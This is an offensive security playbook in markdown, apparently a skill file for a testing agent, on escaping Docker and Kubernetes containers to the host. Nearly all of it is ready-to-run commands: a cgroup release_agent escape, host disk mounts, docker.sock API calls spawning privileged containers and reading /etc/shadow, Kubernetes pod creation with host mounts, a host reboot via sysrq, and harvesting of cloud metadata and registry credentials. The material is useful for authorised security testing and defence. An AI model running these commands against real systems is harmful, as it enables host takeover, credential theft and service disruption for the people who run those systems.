---
name: container-breakout-escape
aliases: ["container-breakout-escape"]
category: vulnerabilities
description: Container breakout and sandbox escape methodology — privileged container escape, capability abuse, socket/docker.sock exploitation, cgroup breakout, kernel exploit chains, and orchestrator-level pivot paths
depends_on: [rce, path-traversal-lfi-rfi]
---

# Container Breakout & Sandbox Escape

Container breakout is the crown jewel of cloud-native attacks. A process inside a container gaining code execution on the host node compromises every container on that node. Every container boundary is a security boundary, and every security boundary has edge cases.

## The Container Security Model

```
┌──────────────────────────────────────────────┐
│ Container (namespaces + cgroups)              │
│ - pid ns: isolated process tree               │
│ - net ns: isolated network stack               │
│ - mnt ns: isolated filesystem                  │
│ - uts ns: isolated hostname                    │
│ - ipc ns: isolated IPC                         │
│ - user ns: isolated UID/GID (if enabled)       │
├──────────────────────────────────────────────┤
│ Linux Kernel (shared)                         │
│ - ALL containers share the SAME kernel        │
│ - A kernel bug is a breakout for everyone      │
├──────────────────────────────────────────────┤
│ Host (bare metal or VM)                       │
│ - Container runtime (dockerd, containerd)      │
│ - Other containers                             │
│ - Host filesystem                              │
└──────────────────────────────────────────────┘
```

## Phase 1: Reconnaissance — Are We In a Container?

### Container Detection

```bash
# Primary indicators
cat /proc/1/cgroup 2>/dev/null | grep -qE '(docker|kubepods|containerd|libpod)' && echo "Container"
ls -la /.dockerenv 2>/dev/null && echo "Docker"
ls -la /run/.containerenv 2>/dev/null && echo "Podman"

# Process 1 inspection — what's PID 1?
cat /proc/1/cmdline 2>/dev/null | tr '\0' ' '
cat /proc/1/status 2>/dev/null | grep -E '^(Name|Pid|CapEff):'

# Mount namespace — container mounts look different
mount | head -20
cat /proc/1/mountinfo 2>/dev/null | head -10

# Network namespace — container IPs often have predictable ranges
ip addr 2>/dev/null || ifconfig
# 172.17.0.x = default docker bridge
# 10.0.x.x = common overlay networks

# Environment variables often leak orchestration context
env | grep -iE '(KUBERNETES|DOCKER|NOMAD|MESOS|MARATHON|ECS|SWARM|RANCHER)'

# /proc/1/environ — PID 1 env often has orchestration secrets
cat /proc/1/environ 2>/dev/null | tr '\0' '\n' | grep -iE '(API|TOKEN|SECRET|PASS|KEY|AUTH)'
```

### Capability Audit

Linux capabilities are the permission bits that matter in containers:

```bash
# Read current capabilities
cat /proc/1/status | grep CapEff
# CapEff: 0000003fffffffff = ALL capabilities = privileged container

# Decode capability bits
capsh --decode=0000003fffffffff 2>/dev/null || \
  python3 -c "
caps = {
    0:'CAP_CHOWN',1:'CAP_DAC_OVERRIDE',2:'CAP_DAC_READ_SEARCH',
    3:'CAP_FOWNER',4:'CAP_FSETID',5:'CAP_KILL',6:'CAP_SETGID',
    7:'CAP_SETUID',8:'CAP_SETPCAP',9:'CAP_NET_BIND_SERVICE',
    10:'CAP_NET_BROADCAST',11:'CAP_NET_ADMIN',12:'CAP_NET_RAW',
    13:'CAP_IPC_LOCK',14:'CAP_IPC_OWNER',15:'CAP_SYS_MODULE',
    16:'CAP_SYS_RAWIO',17:'CAP_SYS_CHROOT',18:'CAP_SYS_PTRACE',
    19:'CAP_SYS_PACCT',20:'CAP_SYS_ADMIN',21:'CAP_SYS_BOOT',
    22:'CAP_SYS_NICE',23:'CAP_SYS_RESOURCE',24:'CAP_SYS_TIME',
    25:'CAP_SYS_TTY_CONFIG',26:'CAP_MKNOD',27:'CAP_LEASE',
    28:'CAP_AUDIT_WRITE',29:'CAP_AUDIT_CONTROL',30:'CAP_SETFCAP',
    31:'CAP_MAC_OVERRIDE',32:'CAP_MAC_ADMIN',33:'CAP_SYSLOG',
    34:'CAP_WAKE_ALARM',35:'CAP_BLOCK_SUSPEND',36:'CAP_AUDIT_READ',
    37:'CAP_PERFMON',38:'CAP_BPF',39:'CAP_CHECKPOINT_RESTORE'
}
hex_val = '0000003fffffffff'
cap_int = int(hex_val, 16)
for bit, name in caps.items():
    if cap_int & (1 << bit):
        print(f'  {name} (bit {bit})')
"
```

### Security Profile Detection

```bash
# AppArmor profile
cat /proc/1/attr/current 2>/dev/null
# SELinux context
cat /proc/1/attr/current 2>/dev/null || id -Z 2>/dev/null

# Seccomp profile — can we call restricted syscalls?
# Test: try to mount something
mount -t tmpfs tmpfs /tmp/test_mount 2>&1
# "Operation not permitted" = seccomp blocking mount

# Check if seccomp is in enforcing mode
grep Seccomp /proc/1/status 2>/dev/null

# Read-only root filesystem?
touch /test_write 2>&1
mount | grep -E '/dev/.*on / ' 2>/dev/null | grep -o 'rw\|ro'
```

## Phase 2: Breakout Vectors by Access Level

### 2A: Privileged Container Escape

`--privileged` gives all capabilities and disables most security profiles.

**Host filesystem mount** (the classic):

```bash
# Find the host disk
fdisk -l 2>/dev/null
lsblk 2>/dev/null
cat /proc/partitions

# Mount host root
mount /dev/sda1 /mnt 2>/dev/null
mount /dev/xvda1 /mnt 2>/dev/null
mount /dev/vda1 /mnt 2>/dev/null
# If device names unknown, iterate:
for dev in /dev/sd* /dev/xvd* /dev/vd* /dev/nvme*; do
    mount $dev /mnt 2>/dev/null && break
done

# Verify — does /mnt/etc/os-release look like a host?
cat /mnt/etc/os-release 2>/dev/null
cat /mnt/etc/hostname 2>/dev/null

# Chroot into host
chroot /mnt /bin/bash
```

**cgroup notify_on_release breakout**:

```bash
# Requires: CAP_SYS_ADMIN, cgroup mounted read-write
mkdir /tmp/cgrp
mount -t cgroup -o memory cgroup /tmp/cgrp 2>/dev/null
mkdir /tmp/cgrp/x

# Set release_agent to our payload
echo 1 > /tmp/cgrp/x/notify_on_release
echo '#!/bin/sh' > /cmd
echo 'chroot /mnt /bin/sh -c "id > /tmp/escaped"' >> /cmd
chmod +x /cmd

host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent

# Trigger release by killing the cgroup
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"
```

**Core_pattern breakout**:

```bash
# Requires: CAP_SYS_ADMIN, writable /proc/sys
# Set core pattern to pipe output to a script
echo '|/tmp/breakout.sh' > /proc/sys/kernel/core_pattern
# Trigger a crash in another process, the core dump runs breakout.sh as root
```

### 2B: Docker Socket Exposure

If `/var/run/docker.sock` is mounted inside the container:

```bash
# Verify socket is accessible
ls -la /var/run/docker.sock 2>/dev/null
curl --unix-socket /var/run/docker.sock http://localhost/version 2>/dev/null

# List all containers
curl --unix-socket /var/run/docker.sock http://localhost/containers/json 2>/dev/null
docker -H unix:///var/run/docker.sock ps 2>/dev/null

# Launch privileged container mounting host root — instant escape
docker -H unix:///var/run/docker.sock run -it --rm \
    --privileged \
    -v /:/host \
    alpine chroot /host /bin/sh

# Without docker CLI — use the API directly
curl --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    -X POST -d '{
        "Image": "alpine",
        "Cmd": ["chroot", "/host", "/bin/sh", "-c", "id > /tmp/pwned"],
        "HostConfig": {
            "Privileged": true,
            "Binds": ["/:/host"]
        }
    }' \
    http://localhost/containers/create
```

**Container breakout via docker.sock without running a new container**:

```bash
# Execute command in another running container
curl --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    -X POST -d '{
        "AttachStdin": false, "AttachStdout": true, "AttachStderr": true,
        "Cmd": ["cat", "/etc/shadow"]
    }' \
    "http://localhost/containers/CONTAINER_ID/exec" 2>/dev/null
```

### 2C: Capability-Specific Breakouts

**CAP_SYS_ADMIN** — the most powerful capability, many breakout paths:

```bash
# Mount host filesystem (if /dev is accessible)
mount /dev/sda1 /mnt

# mount namespace escape via bind mount
mount --bind / /mnt
# /mnt now contains container root — but with different namespace
# Combined with nsenter or chroot...

# Load kernel module (if CAP_SYS_MODULE also present)
insmod /path/to/malicious.ko
```

**CAP_SYS_PTRACE** — trace processes in other PID namespaces:

```bash
# Inject shellcode into a host process
# Requires: CAP_SYS_PTRACE, host PID namespace not isolated
ps aux  # If you see ALL host processes, you're in host PID namespace
# Use ptrace-based tools to inject into host processes
```

**CAP_NET_ADMIN** — network manipulation:

```bash
# ARP spoofing, traffic interception
# Create a new network namespace with host access
```

**CAP_SYS_MODULE** — load kernel modules:

```bash
# Write a trivial kernel module that escalates privileges
# Load it — instant kernel-level breakout
```

**CAP_DAC_READ_SEARCH** — bypass file read permissions:

```bash
# Read host files even if UID doesn't match
cat /host_root/etc/shadow
```

### 2D: Kernel Exploit-Based Breakout

The kernel is shared. A kernel exploit in the container = host root.

```bash
# Kernel version
uname -r
cat /proc/version

# Search for known exploits for this kernel version
# Dirty Cow (CVE-2016-5195), Dirty Pipe (CVE-2022-0847), etc.

# Dirty Pipe test (kernel 5.8 through 5.16.11):
# If uname -r shows 5.8-5.16, test for Dirty Pipe
# Compile and run the PoC to overwrite a suid binary's contents

# OverlayFS exploits — if kernel supports overlay:
grep -q overlay /proc/filesystems && echo "OverlayFS supported"
```

### 2E: Container Runtime CVEs

```bash
# Check container runtime version
runc --version 2>/dev/null
containerd --version 2>/dev/null
dockerd --version 2>/dev/null

# Known breakouts:
# CVE-2019-5736: runc container breakout (overwrite host runc binary)
# CVE-2024-21626: runc file descriptor leak via WORKDIR
# CVE-2022-0492: cgroup v1 release_agent bypass
```

### 2F: procfs/sysfs Escape Paths

```bash
# /proc/sysrq-trigger (if not namespaced)
echo b > /proc/sysrq-trigger 2>/dev/null  # reboot host

# /proc/sys/kernel/modprobe — control module loading
echo "/path/to/script" > /proc/sys/kernel/modprobe

# /proc/kcore or /proc/kallsyms access
cat /proc/kallsyms 2>/dev/null | head  # kernel symbol addresses
# If readable and KASLR is off, KASLR bypass for kernel exploits
```

## Phase 3: Orchestrator-Level Pivoting

### Kubernetes-Specific

```bash
# Check if we're in a pod
cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null
KUBE_TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
KUBE_API="https://${KUBERNETES_SERVICE_HOST}:${KUBERNETES_SERVICE_PORT}"

# List namespaces
curl -sk -H "Authorization: Bearer $KUBE_TOKEN" "$KUBE_API/api/v1/namespaces" 2>/dev/null

# List pods in all namespaces
curl -sk -H "Authorization: Bearer $KUBE_TOKEN" \
    "$KUBE_API/api/v1/pods" 2>/dev/null | grep '"name"'

# Create a privileged pod mounting the host filesystem
curl -sk -H "Authorization: Bearer $KUBE_TOKEN" \
    -H "Content-Type: application/json" \
    -X POST -d '{
        "apiVersion": "v1",
        "kind": "Pod",
        "metadata": {"name": "escape-pod"},
        "spec": {
            "containers": [{
                "name": "escape",
                "image": "alpine",
                "command": ["/bin/sh", "-c", "chroot /host /bin/sh"],
                "volumeMounts": [{"name": "host", "mountPath": "/host"}],
                "securityContext": {"privileged": true}
            }],
            "volumes": [{"name": "host", "hostPath": {"path": "/"}}]
        }
    }' \
    "$KUBE_API/api/v1/namespaces/default/pods" 2>/dev/null
```

### Service Mesh / Sidecar Pivots

```bash
# Istio/Envoy sidecar proxies share the pod network namespace
# Attack the sidecar's admin interface
curl http://localhost:15000/config_dump 2>/dev/null  # Envoy admin
curl http://localhost:15000/clusters 2>/dev/null      # Upstream clusters

# Linkerd proxy
curl http://localhost:4191/metrics 2>/dev/null
```

## Phase 4: Post-Breakout Host Reconnaissance

Once on the host:

```bash
# Find all running containers
docker ps 2>/dev/null
crictl ps 2>/dev/null
ctr containers list 2>/dev/null

# Extract secrets from running containers
docker inspect $(docker ps -q) 2>/dev/null | grep -iE '(ENV|PASS|SECRET|TOKEN|KEY)'

# Check for mounted cloud metadata
curl -s http://169.254.169.254/latest/meta-data/ 2>/dev/null  # AWS
curl -s -H "Metadata-Flavor: Google" http://metadata.google.internal/ 2>/dev/null  # GCP
curl -s -H "Metadata: true" http://169.254.169.254/metadata/instance?api-version=2021-02-01 2>/dev/null  # Azure

# Docker registry credentials
cat ~/.docker/config.json 2>/dev/null
cat /root/.docker/config.json 2>/dev/null

# Container storage — image layers contain secrets
ls /var/lib/docker/overlay2/ 2>/dev/null
```

## Testing Methodology

### Phase 1: Container Detection
- [ ] Detect if running inside a container
- [ ] Identify the container runtime (Docker, containerd, Podman, CRI-O)
- [ ] Determine if inside Kubernetes (service account, env vars)

### Phase 2: Permission Audit
- [ ] Enumerate capabilities (decode CapEff)
- [ ] Check security profiles (AppArmor, SELinux, Seccomp)
- [ ] Test privileged flags
- [ ] Check for mounted sockets (docker.sock, containerd.sock, CRI-O socket)

### Phase 3: Mount Analysis
- [ ] List all mounts — any host paths exposed?
- [ ] Check mount flags (rw? noexec? nosuid?)
- [ ] Check for /proc, /sys writable paths
- [ ] Check for Docker socket / container runtime socket

### Phase 4: Breakout Attempt
- [ ] Test privileged container breakout (host mount, cgroup, core_pattern)
- [ ] Test docker.sock escape
- [ ] Test capability-based breakout (SYS_ADMIN, SYS_PTRACE, NET_ADMIN, SYS_MODULE)
- [ ] Test kernel exploit applicability (version match)
- [ ] Test runtime CVE applicability

### Phase 5: Orchestrator Pivot
- [ ] If Kubernetes: enumerate service account permissions
- [ ] If Kubernetes: attempt pod creation with host mounts
- [ ] Check cloud metadata endpoints from container and host

## Validation

- **Breakout confirmed**: Host command execution from container context
- **Docker socket exploited**: Container launched with host filesystem mount
- **Kernel exploit**: Root shell on host after kernel exploit execution
- **K8s pivot**: Pod created on different node or namespace from compromised pod

## Impact

- Full host/node compromise from a single container
- Access to ALL containers on the compromised node
- Cloud credential theft (IMDS metadata, mounted service account tokens)
- CI/CD pipeline compromise (runner containers often have deployment credentials)
- Lateral movement across cluster nodes

## Pro Tips

1. The docker.sock is the master key — if you find it mounted, you own the host in one command
2. `--privileged` is not the only dangerous flag — `--cap-add=SYS_ADMIN` alone enables most cgroup/release_agent breakouts
3. `CAP_SYS_PTRACE` in a non-isolated PID namespace = trivially trace/inject into host processes
4. Kubernetes service account tokens are often over-privileged — list pods, create pods, exec into pods
5. Cloud metadata endpoints are accessible from containers by default on AWS/GCP — IMDSv2 helps but isn't default
6. The `/proc` filesystem is the most dangerous mount in a container — writable /proc/sys means game over
7. Container image layers are tar archives stored on the host — post-breakout, extract secrets from ALL image layers
8. Sidecar containers share the pod network namespace — compromise the app container, attack the sidecar's admin API
